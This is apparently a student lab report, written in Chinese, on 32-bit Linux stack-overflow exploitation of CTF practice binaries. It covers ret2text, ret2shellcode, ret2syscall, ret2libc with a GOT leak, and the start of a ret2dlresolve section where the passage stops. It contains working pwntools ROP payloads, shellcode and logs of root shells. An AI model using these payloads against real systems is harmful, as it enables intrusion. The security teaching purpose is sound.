# 实验 2A 实验报告：基于栈溢出的 ROP 利用

> 《软件与系统安全》实验 2A　俞乐楠　202628013229090\
> 日期：2026-11-30\
> 代码仓库：https://github.com/Vel044/ex2a-rop\
> 代码与脚本：`exploits/`、`scripts/`；运行日志：`evidence/`\
> 演示视频：`俞乐楠_202628013229090_ex2A_play.mp4`

---

## 0. 摘要

本实验在 32 位 x86 Linux 上复现了 7 道栈溢出利用：

1. **ret2text**：直接跳进程内已有的 `system("/bin/sh")` 代码；
2. **ret2shellcode**：跳到自己写到可执行内存里的 shellcode；
3. **ret2syscall**：手拼 `pop` gadget + `int 0x80` 完成 `execve("/bin/sh", 0, 0)`；
4. **ret2libc1**：跳 `system@plt`，手工伪造 cdecl 参数帧；
5. **ret2libc2**：二进制里没有 `"/bin/sh"`，先用 `gets` 把字符串写进 bss，再 `system(buf2)`；
6. **ret2libc3**：连 `system` 都没有，用 `puts@plt` 泄露 `__libc_start_main@got`，算 libc 基址后二次 ROP；
7. **ret2dlresolve（2015 XDCTF pwn200，Partial RELRO）**：CTF-Wiki 高级 ROP 选做题。不依赖任何 libc
   泄露，而是在可写的 bss 里伪造 `Elf32_Rel / Elf32_Sym / 字符串表`，利用 `PLT0` 把"重定位请求"
   交给动态链接器，让 `_dl_runtime_resolve` 把 `system` 解析出来并直接调用。

---

## 1. 实验环境

| 项目   | 值                                                                                       |
| ------ | ---------------------------------------------------------------------------------------- |
| 宿主   | macOS 26（Apple Silicon M4）                                                             |
| 实验机 | Docker Desktop，`ubuntu:22.04`，`--platform linux/amd64`                                 |
| 内核   | 6.12.54-linuxkit（aarch64；32 位 ELF 由 qemu 转译运行）                                  |
| libc   | glibc 2.35（Ubuntu 22.04 i386）                                                          |
| 工具   | gcc-multilib、gdb（+ gdb-multiarch）、pwntools 4.13.1、ROPgadget 7.7、patchelf、binutils |

环境用 Docker 起，当前目录挂到容器的 `/work`，之后所有命令都在容器里执行：

```bash
./docker/build.sh && ./docker/shell.sh      # 宿主机：构建（有缓存则几秒）并进入容器
python3 scripts/check_env.py                # 容器内：确认工具链可用
```

32 位进程的地址空间由内核用 `mm_struct` / `vm_area_struct` 组织，代码、数据、共享库各占一段。
本实验的七道题，攻击的都只是其中两段：**代码段**（现成的 `system`、`gets`、`int 0x80`）与**数据段**（bss）。

![Linux 进程虚拟内存的组织方式：`task_struct → mm_struct → vm_area_struct` 描述每一段虚拟内存（来源：课件 P6）](figures/lecture-p06-memlayout.png)

---

## 2. ret2text：第一次栈溢出

### 2.1 题干

讲义发下来的是 `challenges/ret2text/` 这个目录，里面只有一个源码、一个编译好的程序、一个 5 行的脚本：

| 文件         | 是什么             | 拿它干什么                             |
| ------------ | ------------------ | -------------------------------------- |
| `ret2text.c` | 495 字节的 C 源码  | 看漏洞在哪、程序里已经有什么现成的东西 |
| `ret2text`   | 10 KB 的 32 位 ELF | 真正要打的程序                         |
| `exploit.py` | 讲义给的 5 行脚本  | 只需要填两个数：偏移、目标地址         |

源码原文：

```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("/bin/sh");
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("There is something amazing here, do you know anything?\n");
    gets(buf);
    printf("Maybe I will tell you next time !");

    return 0;
}
```

先看它是个什么程序：

```shell
$ file challenges/ret2text/ret2text
challenges/ret2text/ret2text: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=4f13f004f23ea39d28ca91f2bb83110b4b73713f, with debug_info, not stripped
$ pwn checksec challenges/ret2text/ret2text
[*] '/work/challenges/ret2text/ret2text'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
    Debuginfo:  Yes
```

讲义给的脚本：

```python
#!/usr/bin/env python
from pwn import *

sh = process('./ret2text')
target = 0x804863a
sh.sendline('A' * (0x6c + 4) + p32(target))
sh.interactive()
```

**这道题只有两个数要确定**：`0x6c + 4`（垃圾要填多长）和 `0x804863a`（返回地址改成什么）。

### 2.2 目的：让它执行 `secure()` 里那条 `system("/bin/sh")`

源码里本来就有一条能开 shell 的语句：

```c
void secure(void) {
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if (input == secretcode)      // ← 随机数，正常输入永远猜不中
        system("/bin/sh");
}
```

`secretcode` 是 `rand()` 出来的，靠输入猜中不现实。但我们**根本不需要进入 `secure()`**——
只要跳到那条 `system` 调用上就行，它编译出来是：

```asm
 804863a: movl   $0x8048763,(%esp)   ; 0x8048763 = "/bin/sh"
 8048641: call   8048490 <system@plt>
```

于是目标变成一句话：**把 `main` 的返回地址改成 `0x0804863a`**，`main` 一执行 `ret` 就落到这两条指令上，
`system("/bin/sh")` 直接被调起来。（`0x8048763` 是字符串地址，`objdump -d` 或 `strings -tx` 都能查到。）

### 2.3 它为什么能被打：`gets` 与栈帧

`main` 里唯一的漏洞是 `gets(buf)`：它不检查长度，一直写到换行为止，`buf` 之后压着的东西会被全部盖掉。
"能盖多少"取决于 `buf` 在栈上的位置，所以先要把栈帧搞清楚：

- 参数从右向左压栈，`call` 压入返回地址，`ret` 弹出返回地址；
- 被调函数的序言是 `push ebp; mov ebp, esp; sub esp, N`，尾声是 `leave; ret`（等价 `mov esp, ebp; pop ebp; ret`）；
- 参数放在**栈**上而不是寄存器里，这是 32 位 cdecl 与 RISC 的最大区别，也正是后面能"伪造栈帧"的前提。

![x86 函数调用约定：caller 压参、`call` 等价于 `push 返回地址; jmp`，callee 的序言/尾声就是上面三条指令（来源：课件 P15）](figures/lecture-p15-calling.png)

以 `ret2text` 的 `main` 为例，只需要看懂三条指令：

```asm
08048648 <main>:
 8048648: push   %ebp
 8048649: mov    %esp,%ebp
 804864b: and    $0xfffffff0,%esp     ; ① 16 字节对齐
 804864e: add    $0xffffff80,%esp     ; ② 给本函数留 0x80 字节
 ...
 80486a7: lea    0x1c(%esp),%eax     ; ③ eax = &buf = esp + 0x1c，只算地址，esp 不变
 80486ab: mov    %eax,(%esp)         ; 把 &buf 写到栈顶那个参数槽，esp 也不变
 80486ae: call   8048460 <gets@plt>  ; 这时才压返回地址：esp -= 4
```

注意这两条指令**都不移动栈指针**：`lea` 只写 `eax`，`mov %eax,(%esp)` 只写内存。
整段 `main` 里真正改动 `esp` 的只有 `push ebp`、`and`、`add`/`sub esp`、`call` 和 `leave`。

**① `and $0xfffffff0,%esp`：16 字节对齐**

`gcc` 在调用函数前要求 `esp` 是 16 的倍数（SSE 指令的要求）。这条把 `esp` 的低 4 位清零、向下取整，
可能吃掉 0/4/8/12 字节——`buf` 和 `ebp` 之间那段"空隙"就是这么来的。

**② `add $0xffffff80,%esp`：留 0x80 字节**

`0xFFFFFF80` 就是 `-0x80` 的补码（`0xFFFFFF80 + 0x80 = 0x100000000`，截断成 32 位是 0），
所以这条等价于 `sub esp, 0x80`。为什么正好 0x80：

- **16 字节**：出参区，`setvbuf` 的 4 个参数就写在这里（`movl $2,0x8(%esp)` 那几条）；
- **100 字节**：`char buf[100]`；
- **12 字节**：填充。栈帧大小要是 16 的倍数，`16 + 100 = 116` 凑到 `128`，多出的 12 字节不放东西，只为对齐；
- 合计 `0x10 + 0xc + 0x64 = 0x80`。

**③ `lea 0x1c(%esp),%eax`：`buf` 的起点**

`0x1c` = 16（出参区）+ 12（填充），所以 `buf = esp + 0x1c`。

![main 的栈帧：esp 往上依次是 16 字节出参区、12 字节填充、100 字节 buf、8 字节对齐空隙、保存的 ebp 和返回地址](figures/fig-frame-layout.png)


于是 `buf` 写满 100 字节后，还要再越过对齐空隙和保存的 `ebp`，才够到返回地址：

```
buf → ebp      = 0x64（buf）+ 0x8（对齐空隙）= 0x6c
buf → 返回地址 = 0x6c + 4 = 0x70 = 112
```

对齐空隙并不固定：进入 `main` 时 `esp` 的对齐不同，它就可能是 0/4/8/12，偏移随之变化。
ret2libc3 第二次进 `main` 时就是 0x68（见第 7 章）。

实测：`scripts/gdb32.sh` 把 qemu 的 gdbstub 和 gdb 连起来，只有十几行：

```bash
#!/usr/bin/env bash
# 用 qemu-i386-static 的 gdbstub 调试 32 位目标（Apple Silicon 的 Docker 里 ptrace 用不了）
# 用法:
#   ./scripts/gdb32.sh challenges/ret2text/ret2text
#   ./scripts/gdb32.sh challenges/ret2text/ret2text -ex "b *0x80486ae" -ex c -ex "p/x \$ebp" -ex "x/wx \$esp"
set -euo pipefail
cd "$(dirname "$0")/.."
BIN="${1:?用法: gdb32.sh <bin> [gdb -ex ...]}"
shift || true

# 端口默认随机：上一次没退干净的 qemu 会占着 1234，导致新 qemu 起不来、gdb 连到僵死的旧桩
PORT="${PORT:-$(python3 -c 'import socket; s=socket.socket(); s.bind(("",0)); print(s.getsockname()[1]); s.close()')}"

LOG="$(mktemp /tmp/gdb32-qemu.XXXXXX.log)"
qemu-i386-static -g "$PORT" "$BIN" >"$LOG" 2>&1 &
QPID=$!
cleanup() { kill "$QPID" 2>/dev/null || true; }
trap cleanup EXIT

# 给桩 1 秒启动时间；顺便检查 qemu 没当场死掉（端口占用、路径错都会立刻退）
sleep 1
if ! kill -0 "$QPID" 2>/dev/null; then
    echo "qemu 启动失败，日志：$LOG" >&2
    cat "$LOG" >&2
    exit 1
fi

set +e
gdb-multiarch -q "$BIN" \
    -ex "set architecture i386" \
    -ex "set remotetimeout 20" \
    -ex "target remote localhost:$PORT" "$@"
RC=$?
set -e
if [ $RC -ne 0 ] && [ -s "$LOG" ]; then
    echo "--- qemu 日志 ---" >&2
    cat "$LOG" >&2
fi
exit $RC
```

断在 `call gets` 上量一次：

```bash
$ ./scripts/gdb32.sh challenges/ret2text/ret2text \
      -ex "b *0x80486ae" -ex "c" -ex "p/x \$ebp" -ex "x/wx \$esp" \
      -ex "p/x \$ebp - *(unsigned int*)\$esp"
Breakpoint 1, 0x080486ae in main ()
$1 = 0x408006e8                     ; ebp
0x40800660:     0x4080067c          ; [esp] 里存的是 buf 的地址
$2 = 0x6c                           ; ebp - buf = 0x6c
```

`0x80486ae` 是反汇编里 `call gets@plt` 那条指令的代码段地址；断在这里读出 `ebp` 和 `buf`，
相减即 `ebp - buf = 0x6c`，再加 4 字节就是返回地址的偏移 `0x70`。

### 2.4 利用：112 字节垃圾 + 一个地址

**利用**：直接把 `main` 的返回地址改成 `0x0804863a`。这里有一个细节：我们跳进去时 `esp`
正好指向"返回地址之后"的 payload 数据，`movl $0x8048763,(%esp)` 只是把指针写到 `[esp]`，
随后的 `call` 会把返回地址压栈，于是 `system` 看到的 `[esp+4]` 正是这个指针 —— 参数天然对齐，
**不需要额外的假返回地址**（这一点与第 5 章的 ret2libc1 不同）。

![ret2text 的覆盖方案：前 0x70 字节（0x6c 垃圾 + 4 字节 ebp）填满后，下一个 4 字节就落在 main() 的返回地址上（来源：课件 P22）](figures/lecture-p22-ret2text.png)

payload 就是那 116 个字节：`b"A" * 0x70 + p32(0x0804863a)`。完整脚本见仓库里的 `exploits/ret2text.py`。


### 2.5 实践

把上面推出来的两个数写进脚本，在容器的 `/work` 下运行：

```bash
$ PROVE=1 python3 exploits/ret2text.py    # 自动执行 id 并校验
```

运行结果：

```
[+] Starting local process './challenges/ret2text/ret2text': pid 36
[+] __PWNED_RET2TEXT__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2text 利用成功
```

拿到 `uid=0(root)`，说明 `main` 的返回地址确实被改成了 `0x0804863a`，`system("/bin/sh")` 跑起来了。

（`exit` 之后靶程序会再崩一次，这是正常的：返回地址已经被改掉，shell 退出后回不到原来的 `main`。）

---

## 3. ret2shellcode：让数据段变得可执行

> 打 shellcode 需要**同时**满足两个条件：存在一块权限为 `rwx` 的内存区域（r 可读、w 可写、x 可执行），且程序恰好有一个往该地址写数据的操作。
> 这种“完美的巧合”在现实里几乎不存在——这也是后面几道题转而复用已有代码（ROP）的原因。

**漏洞**：

```c
#include <stdio.h>
#include <string.h>

char buf2[100];

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("No system for you this time !!!\n");
    gets(buf);
    strncpy(buf2, buf, 100);
    printf("bye bye ~");

    return 0;
}
```

`strncpy` 相当于给攻击者提供了一种"把数据搬到指定可写地址"的方法，而 `buf2` 就在 bss。
思路：payload 开头放 shellcode（长度 44 字节 < 100，`strncpy` 会把它一起搬过去），
中间填满到 0x70，最后把返回地址改成 `0x0804a080`。

**执行顺序**：

1. **`gets(buf)`** 把 payload 读进 `buf`，顺带**覆盖** `main` 的返回地址（和前一题一样）；
2. **`strncpy(buf2, buf, 100)`** 把 `buf` 前 100 字节**搬到** `.bss` 的 `buf2`；
3. **`main` 返回时执行 `ret`**，跳到 `0x0804a080`，也就是 `buf2` 的开头。

之所以 shellcode 必须放最前面，是因为第 3 步跳的是 `buf2[0]`，而第 2 步只搬 100 字节——
后面的填充和返回地址不会被搬过去，也不需要被搬过去。

这个地址是**反编译后从符号表**里读出来的：

```shell
$ nm challenges/ret2shellcode/ret2shellcode | grep buf2
0804a080 B buf2
```

`B` 表示它是 `.bss` 里的符号；程序没开 PIE，所以这个地址每次运行都固定，可以直接写进 payload。

![ret2shellcode 的覆盖方案：payload 开头放 shellcode，`strncpy` 把它搬进 bss 的 buf2，返回地址改指 buf2（来源：课件 P28）](figures/lecture-p28-shellcode.png)

**踩到的坑：`.bss` 到底能不能执行？**

`readelf -l` 里只有三行与执行权限有关：

```
LOAD  0x000000 0x08048000 R E     ; 代码
LOAD  0x000f08 0x08049f08 RW      ; 数据 ← buf2 在这里
GNU_STACK                    RWE  ; 栈 ← buf 在这里
```

原版把返回地址指到 `0x0804a080`，进程在取指第一条指令时就 SIGSEGV。
当年 32 位内核会给 `GNU_STACK=RWE` 的程序 `READ_IMPLIES_EXEC`，可读页一并可执行；qemu 不走这条路。
`checksec` 显示 `NX disabled` 只看 `GNU_STACK`，数据段仍然是 `RW`。

所以我写了 `scripts/make_data_exec.py`，只把数据段这一处补成 `RWX`，payload 完全不变：

```
LOAD  0x000f08 0x08049f08 RW  →  RWE
```

```python
shellcode = asm(shellcraft.sh())                 # 44 字节
payload = shellcode.ljust(0x70, b"A") + p32(0x0804a080)
```

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2shellcode.py
```

```
[*] shellcode length = 44
[+] Starting local process './challenges/ret2shellcode/ret2shellcode_exec': pid 100
 !!!
bye bye ~__PWNED_RET2SHELLCODE__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2shellcode 利用成功
```

---

## 4. ret2syscall：自己拼一次系统调用

**漏洞**：

```c
#include <stdio.h>
#include <stdlib.h>

char *shell = "/bin/sh";          // 字符串本体编进 .rodata（0x080be408）；shell 只是指向它的指针

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);
    
    char buf[100];

    printf("This time, no system() and NO SHELLCODE!!!\n");
    printf("What do you plan to do?\n");
    gets(buf);

    return 0;
}
```

这题是**静态链接**的：`rop` 里**带着完整 libc**，所以程序里没有 `system`，但数据段里有一条现成的 `"/bin/sh"`。

x86-32 系统调用走 `int 0x80`，`eax = 系统调用号`，参数依次在 `ebx, ecx, edx, esi, edi, ebp`。
`execve` 是 11 号，`execve("/bin/sh", NULL, NULL)` 需要：

```
eax = 0x0b    ebx = &"/bin/sh"    ecx = 0    edx = 0    然后 int 0x80
```

课件里给的过程很直观——先在 `.rodata` 里 `grep` 到 `"/bin/sh"`，再用 `ROPgadget` 过滤出需要的 `pop` 与 `int 0x80`：

![课件里定位要素的过程：`.rodata` 中找 `"/bin/sh"`，再用 ROPgadget 过滤 pop / int（来源：课件 P35）](figures/lecture-p35-syscall.png)

用 `ROPgadget` 找 gadget，用 `grep` 找字符串：

```shell
$ ROPgadget --binary challenges/ret2syscall/rop --only "pop|ret" \
    | grep -E "^0x[0-9a-f]+ : (pop eax|pop ecx ; pop ebx|pop edx) ; ret$"
0x080bb196 : pop eax ; ret
0x0806eb91 : pop ecx ; pop ebx ; ret
0x0806eb6a : pop edx ; ret
$ ROPgadget --binary challenges/ret2syscall/rop --only "int" | grep "int 0x80"
0x08049421 : int 0x80
$ grep -abo "/bin/sh" challenges/ret2syscall/rop
484360:/bin/sh                      # grep 打的是十进制：484360 = 0x76408
```

`0x08048000` 是第一个 `PT_LOAD` 的 `p_vaddr`（`readelf -l` 里就写着：`LOAD 0x000000 0x08048000`），
文件中偏移 `0` 的位置映射到它，于是 `0x08048000 + 0x76408 = 0x080be408`。

四条 gadget 都是 libc 机器码里的零散指令，不是函数入口：`pop ecx ; pop ebx ; ret` 在
`__lll_unlock_wake_private+0x21`，`int $0x80` 在 `__libc_setup_tls+0x141`。这题借的只是这几个字节。

![ret2syscall 的 ROP 链：先用 gadget 把 eax/ebx/ecx/edx 摆好，再 `int 0x80` 触发 execve](figures/fig-ret2syscall.png)

```python
payload = flat(
    b"A" * 0x70,
    POP_EAX_RET,      # pop eax ; ret
    0xB,              # → eax = 11（__NR_execve）
    POP_ECX_EBX_RET,  # pop ecx ; pop ebx ; ret
    0,                # → ecx = 0（argv）
    BIN_SH,           # → ebx = "/bin/sh"
    POP_EDX_RET,      # pop edx ; ret
    0,                # → edx = 0（envp）
    INT_80,           # int 0x80
)
```

**执行顺序**：

1. **定位 `"/bin/sh"`**：它在 `.rodata`（`0x080be408`），源码里的 `shell` 只是指向它的指针；
2. **溢出 `buf`**：`0x70` 字节垃圾之后是一串 4 字节的值——要么是下一个 gadget 的地址，要么是被弹进寄存器的数；
3. **`ret` 之后执行代码段里的指令**：`pop eax ; ret` 把 `0xb` 弹进 `eax`，`pop ecx ; pop ebx ; ret` 弹进 `ecx = 0`、`ebx = 0x080be408`，`pop edx ; ret` 弹进 `edx = 0`，最后 `int 0x80` 触发 `execve`。

![前两次 ret 的 esp / eip 变化：`ret` 只做 `eip = [esp]; esp += 4`，`pop` 再取走一个 4 字节，于是下一次 `ret` 读到的就是链上的下一个地址](figures/fig-ret-walk.png)

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2syscall.py
```

```
[+] Starting local process './challenges/ret2syscall/rop': pid 118
__PWNED_RET2SYSCALL__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2syscall 利用成功
```

---

## 5. ret2libc1：手工伪造 system 的栈帧

**漏洞**：

```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

char *shell = "/bin/sh";          // 字符串本体在 .rodata（0x08048720）
char buf2[100];

void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("shell!?");        // 参数是 "shell!?"，不是 /bin/sh：走这条路拿不到 shell
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf1[100];

    printf("RET2LIBC >_<\n");
    gets(buf1);

    return 0;
}
```

`secure()` 里有 `system("shell!?")`——参数是错的；但 `rodata` 里有现成的 `"/bin/sh"`。

链上只要两个地址：**跳到哪**（`system@plt`）和**参数在哪**（`"/bin/sh"`）：

```shell
$ objdump -d -j .plt challenges/ret2libc1/ret2libc1 | sed -n '/<system@plt>:/,+1p'
08048460 <system@plt>:
 8048460: ff 25 18 a0 04 08    jmp    *0x804a018
$ grep -abo "/bin/sh" challenges/ret2libc1/ret2libc1
1824:/bin/sh                      # 1824 = 0x720；0x08048000 + 0x720 = 0x08048720
```

`system@plt` 那条 `jmp *0x804a018` 跳的就是 `system` 的真实地址。

源码里的 `shell` 是另一个东西——`nm` 显示它是 `0x0804a03c` 处的**指针变量**，它存的值才是 `0x08048720`：

```shell
$ nm challenges/ret2libc1/ret2libc1 | grep -E " (shell|buf2)$"
0804a03c D shell
0804a080 B buf2
```

按照 32 位 x86 上 C 语言默认使用的调用约定，`system` 读 `[esp+4]`。
所以用 `ret` 进入 `system` 时，栈必须摆成下面这样：`[esp]` 是 `system` 的返回地址（随便填），
`[esp+4]` 才是参数。

![ret2libc1 的覆盖方案：返回地址处放 system 地址，紧跟一个占位返回地址，再跟参数指针；system 只按 cdecl 读 [esp+4]（来源：课件 P46）](figures/lecture-p46-libc1.png)

```python
payload = flat(
    b"A" * 0x70,
    SYSTEM_PLT,       # ret -> system@plt
    0xCCCCCCCC,       # system 的假返回地址
    BINSH,            # system 的参数
)
```

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2libc1.py
```

```
[+] Starting local process './challenges/ret2libc1/ret2libc1': pid 136
__PWNED_RET2LIBC1__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2libc1 利用成功
```

---

## 6. ret2libc2：先用 gets 写字符串

**漏洞**：

```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

char buf2[100];                   // 全局数组，在 .bss（0x0804a080）：可读可写，可以拿来存字符串

void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("no_shell_QQ");    // 存在 system@plt，但参数不是 /bin/sh
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf1[100];

    printf("Something surprise here, but I don't think it will work.\n");
    printf("What do you think ?");
    gets(buf1);

    return 0;
}
```

整个文件里都没有 `"/bin/sh"` 字符串：

```shell
$ strings -a challenges/ret2libc2/ret2libc2 | grep -c "/bin/sh"
0
```

所以字符串得自己写进去：`buf2` 在 `.bss`，可写，`gets@plt` 也现成，让 `gets(buf2)` 把 `"/bin/sh"` 读进去，
再 `system(buf2)`。链上每个被 `ret` 调用的函数占两格——**返回地址**和**参数**：

```
0x70  gets@plt
0x74  pop ebx ; ret      ← gets 的返回地址
0x78  buf2               ← gets 的参数：字符串读到这
0x7c  system@plt
0x80  0xcccccccc         ← system 的返回地址（随便填）
0x84  buf2               ← system 的参数
```

`gets` 返回时，栈顶指针 `esp` 停在 `0x78` 那一格（`gets` 的参数 `buf2`）：
`pop ebx` 把这格当数据取走，栈顶上移到 `0x7c`；它的 `ret` 把 `0x7c` 上的 `system@plt` 装进 `eip`，
栈顶再上移到 `0x80`。于是 `system` 读栈顶 `[esp] = 0xcccccccc` 当返回地址、
读 `[esp+4] = buf2` 当参数。

```shell
$ ROPgadget --binary challenges/ret2libc2/ret2libc2 --only "pop|ret" | grep "pop ebx ; ret"
0x0804843d : pop ebx ; ret
```

![ret2libc2 的覆盖方案：gets → pop ebx; ret → system；中间的 pop 吃掉 gets 的参数，顺便让 esp 停在 system 的参数位置（来源：课件 P53）](figures/lecture-p53-libc2.png)

第一次输入是 ROP 链：

```python
payload = flat(
    b"A" * 0x70,
    GETS_PLT,         # ret -> gets
    POP_EBX_RET,      # gets 的返回地址；同时把 gets 的参数弹出栈
    BUF2,             # gets(buf2, ...) 的目标地址
    SYSTEM_PLT,       # pop 之后再 ret 到 system
    0xCCCCCCCC,       # system 的假返回地址
    BUF2,             # system 的参数，此时已是 "/bin/sh"
)
```

执行流：`main` 返回 → `gets(buf2)`（等第二次输入）→ `pop ebx`（吃掉 buf2）→ `ret` 到 `system`
→ 此时 `[esp+4]` 还是 `buf2` → `system("/bin/sh")`。第二次输入只有 `b"/bin/sh"`。

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2libc2.py
```

```
[+] Starting local process './challenges/ret2libc2/ret2libc2': pid 156
__PWNED_RET2LIBC2__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2libc2 利用成功
```

---

## 7. ret2libc3：泄露 libc 基址再打第二轮

**漏洞**：

```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

char buf2[100];                   // 全局数组，在 .bss（0x0804a080）

void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        puts("no_shell_QQ");      // 这里只有 puts，没有 system：system@plt 不存在
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf1[100];

    printf("No surprise anymore, system disappeard QQ.\n");
    printf("Can you find it !?");
    gets(buf1);

    return 0;
}
```

程序里既没有 `system`，也没有 `"/bin/sh"`，唯一的漏洞还是 `gets`。

泄露靠 `puts`：它的参数是一个地址，`puts` 从这个地址开始把内存内容当字符串打印到 `\0`，
打的不是地址本身，而是那几格里的字节。所以把 `__libc_start_main@got` 的**槽地址** `0x0804a024` 传给它：

```
0x0804a024: 60 35 86 40     ← 0x40863560，__libc_start_main 的运行时地址
0x0804a028: a0 59 8b 40     ← 0x408b59a0，另一格已解析的地址
0x0804a02c: b6 84 04 08     ← 0x080484b6，还没解析，仍是 PLT 桩
0x0804a030: c6 84 04 08     ← 0x080484c6，同上
0x0804a034: 00              ← 打到 0 停，puts 再补一个换行
```

所以实际输出是 16 字节加一个换行，前 4 字节才是要的那个地址，脚本只取这 4 字节。
每次运行这个地址都不同（ASLR），libc 是共享库（页对齐基址 + 固定偏移），减去已知偏移即得基址：

```
libc_base = leak - offset(__libc_start_main)
system    = libc_base + offset(system)
binsh     = libc_base + offset("/bin/sh")
```

本环境（glibc 2.35 i386）的地址和偏移：

```shell
$ objdump -d -j .plt challenges/ret2libc3/ret2libc3 | grep "<puts@plt>:"
08048460 <puts@plt>:
$ objdump -R challenges/ret2libc3/ret2libc3 | grep __libc_start_main
0804a024 R_386_JUMP_SLOT   __libc_start_main@GLIBC_2.0
$ readelf -sW challenges/ret2libc3/ret2libc3 | grep -E " main$"
    77: 08048618   126 FUNC    GLOBAL DEFAULT   13 main

$ readelf -sW /lib/i386-linux-gnu/libc.so.6 | grep -E " (system|__libc_start_main)@@"
   964: 00021560   358 FUNC    GLOBAL DEFAULT   15 __libc_start_main@@GLIBC_2.34
  2166: 00048180    63 FUNC    WEAK   DEFAULT   15 system@@GLIBC_2.0
$ strings -a -t x /lib/i386-linux-gnu/libc.so.6 | grep "/bin/sh"
 1bd0d5 /bin/sh
```

这一组命令给的都是静态信息：`puts@plt` 的地址、`__libc_start_main` 的 GOT 项、`main` 的地址，
以及 `system` 和 `"/bin/sh"` 在 libc 里的偏移。缺的是这两个东西**在这次运行中的真实地址**——
它们取决于 libc 被加载到哪里。

所以第一次攻击只做一件事：泄露 `__libc_start_main` 的运行时地址，并把返回地址指向 `main`，
让程序回到 `main` 可以再溢出一次；第二次才用算出来的 `system` 和 `"/bin/sh"` 地址去打。

第一步的 payload：

```python
payload1 = flat(
    b"A" * 0x70,
    PUTS_PLT,     # ret -> puts@plt
    MAIN,         # puts 的返回地址：必须是 main，打完泄露值才能再溢出一次
    GOT_LSM,      # puts 的参数：__libc_start_main 的 GOT 项
)
```

第三个字段必须是"返回地址"，即 `main`，这样 `puts` 打完泄露值后会重新回到 `main`。

![ret2libc3 第一阶段：puts 打印 __libc_start_main@got 的内容，返回地址指向 main 以便二次溢出（来源：课件 P67）](figures/lecture-p67-libc3.png)

**关键细节：第二次进入 main 的偏移是 0x68，不是 0x70。**

`main` 第一次是 `__libc_start_main` 用 `call` 进来的，进入时 `esp % 16 = 0xc`（`ebp & 0xf = 8`）。
第二次是我们 `ret` 进去的：此时 `esp` 正好落在"payload 中 `main` 字段之后 4 字节"的位置，
`esp % 16 = 0`，`push ebp` 后 `ebp & 0xf = 0`，于是

```
buf → 返回地址 = (ebp & 0xf) + 0x68 = 0x68
```

第二步的 payload：

```python
payload2 = flat(
    b"A" * 0x68,  # 第二次进 main 的偏移是 0x68，不是 0x70
    SYSTEM,       # ret -> system
    0xDEADBEEF,   # system 的假返回地址
    BINSH,        # system 的参数
)
```

![ret2libc3 第二阶段：`0x68` 字节垃圾之后依次是 `system`、假返回地址、`"/bin/sh"`（来源：课件 P68）](figures/lecture-p68-libc3.png)

图里最后一项的标注沿用了上一页的"puts 函数的参数"，第二阶段这一格是 `system` 的参数。

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2libc3.py
```

```
[*] libc = /lib/i386-linux-gnu/libc.so.6 | __libc_start_main=0x21560 system=0x48180 /bin/sh=0x1bd0d5
[+] Starting local process './challenges/ret2libc3/ret2libc3': pid 177
[+] __libc_start_main = 0x40863560 ; libc base = 0x40842000
__PWNED_RET2LIBC3__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2libc3 利用成功
```

`0x40863560 - 0x21560 = 0x40842000`，与脚本算出来的基址一致；两次溢出用的是同一个进程，所以基址只泄露一次就够。
第二次 payload 里的两个地址也是这么加的：`0x40842000 + 0x48180 = 0x4088a180`（`system`）、
`0x40842000 + 0x1bd0d5 = 0x409ff0d5`（`"/bin/sh"`）。

---

## 8. 高级 ROP 选做：ret2dlresolve（2015 XDCTF pwn200）

- 来源：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/>
- 题目：2015 XDCTF pwn200，32 位，**Partial RELRO**
- 目标：`challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32`

**漏洞**：

```c
#include <unistd.h>
#include <stdio.h>
#include <string.h>

void vuln()
{
    char buf[100];              // 栈上的局部数组，在 ebp-0x6c
    setbuf(stdin, buf);         // 把 stdin 的缓冲区也设成这块 buf（同样是 100 字节）
    read(0, buf, 256);          // 从 fd 0 最多读 256 字节：buf 只有 100，多出 156 字节往上写
}
int main()
{
    char buf[100] = "Welcome to XDCTF2015~!\n";

    setbuf(stdout, buf);         // 把 stdout 的缓冲区设成这块栈上的 buf（100 字节，BUFSIZ 是 8192）
